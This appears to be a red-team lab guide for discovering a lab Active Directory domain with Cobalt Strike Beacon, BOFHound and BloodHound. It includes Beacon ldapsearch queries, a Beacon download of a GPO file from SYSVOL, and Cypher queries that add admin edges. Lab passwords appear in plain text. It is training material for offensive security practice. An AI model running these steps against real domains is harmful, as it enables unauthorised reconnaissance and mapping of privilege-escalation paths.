!INSTRUCTIONS[](https://raw.githubusercontent.com/ZeroPointSecurity/LabContent/refs/heads/main/header.md)

# Introduction

Hello @lab.User.FirstName @lab.User.LastName.

The objective of this lab is to carry out discovery of the CONTOSO domain.  By the end, you will be able to collect data and map attack paths in BloodHound, in a more OPSEC-safe way than using the default collectors.

Log into @lab.VirtualMachine(attacker-desktop).SelectLink with the password +++@lab.VirtualMachine(attacker-desktop).Password+++.

===

## BOFHound

1. [ ] Launch Cobalt Strike and connect to the team server.
2. [ ] Interact with the Beacon.
3. [ ] Enumerate the domain, users, groups, OUs, and GPOs.

    ```Beacon-nocolor
    ldapsearch (|(objectClass=domain)(objectClass=organizationalUnit)(objectClass=groupPolicyContainer)) --attributes *,ntsecuritydescriptor
    ldapsearch (|(samAccountType=805306368)(samAccountType=805306369)(samAccountType=268435456)) --attributes *,ntsecuritydescriptor
    ```

1. [] Copy the raw Beacon logs to the Attacker Desktop.
  1. From the Windows Terminal, open a tab for Ubuntu.
  2. +++cd /mnt/c/Users/Attacker/Desktop+++
  3. +++scp -r attacker@10.0.0.5:/opt/cobaltstrike/logs .+++
  4. The password is +++Passw0rd!+++.

1. [] Parse the logs with BOFHound
  1. +++bofhound -i logs+++

===

## BloodHound

1. [] Run BloodHound.
  1. From the taskbar, open Docker Desktop.
  
	!IMAGE[docker-desktop.png](instructions347710/docker-desktop.png)

  2. Click the **Containers** link on the left-hand side.
  3. Start all the containers by clicking the 'play' button, and wait for them to start.
  4. From the taskbar, open Microsoft Edge.
  5. Click the BloodHound shortcut in the favourites bar, or manually browse to +++http://localhost:8080/ui/login+++
  6. The browser should autofil the credentials.  If not, use +++admin+++ : +++eA%N4frBrnn2+++.

    > [!HELP] You'll likely be prompted to set a new password. You can change it to anything you want.

1. [] Ingest the BOFHound data.
  1. After first login, click the 'start by uploading your data' link.
  1. On the new page, click the 'Upload File(s)' button and select the JSON files produced by BOFHound.

		> [!HINT] They will be in *C:\\Users\\Attacker\\Desktop\\*.

  1. Wait until the status reaches 'Complete'.

1. [] Click the **Explore** link in the left-hand menu.
1. [] Select the Cypher query search box.
1. [] Using the following cypher query, search for GPOs in BloodHound:
  1. +++Match (n:GPO) return n+++
  1. Click **Run**.

1. [] Select the 'Workstation Admins' GPO.
  1. Take note of its Gpcpath.
  1. Expand its 'Affected Objects' and select 'Computers'.

1. [] Select each computer and note their Obiect ID.

===

## Restricted Groups Data

1. [] Using the gpcpath for the Workstations Admins GPO, download its **GptTmpl.inf** file using Beacon.

    ```Beacon-nocolor
    ls \\contoso.com\SysVol\contoso.com\Policies\{2583E34A-BBCE-4061-9972-E2ADAB399BB4}\Machine\Microsoft\Windows NT\SecEdit\
    download \\contoso.com\SysVol\contoso.com\Policies\{2583E34A-BBCE-4061-9972-E2ADAB399BB4}\Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf
    ```
1. [] Sync the file to your Attacker Desktop.

    > [!HINT] View > Downloads.

1. [] Open the file in Notepad (or VSCode).
  1. Note the SID of the domain group.

1. [] Add the custom edges in BloodHound.

    ```Cypher
    MATCH (x:Computer{objectid:'S-1-5-21-3926355307-1661546229-813047887-2101'})
    MATCH (y:Group{objectid:'S-1-5-21-3926355307-1661546229-813047887-1106'})
    MERGE (y)-[:AdminTo]->(x)
    ```
    ```Cypher
    MATCH (x:Computer{objectid:'S-1-5-21-3926355307-1661546229-813047887-2102'})
    MATCH (y:Group{objectid:'S-1-5-21-3926355307-1661546229-813047887-1106'})
    MERGE (y)-[:AdminTo]->(x)
    ```

BloodHound will now show that rsteel has local administrative privileges on WKSTN-1 and 2.

<br />

> [!KNOWLEDGE] In this lab, you have used LDAP queries and BloodHound to map part of the CONTOSO domain.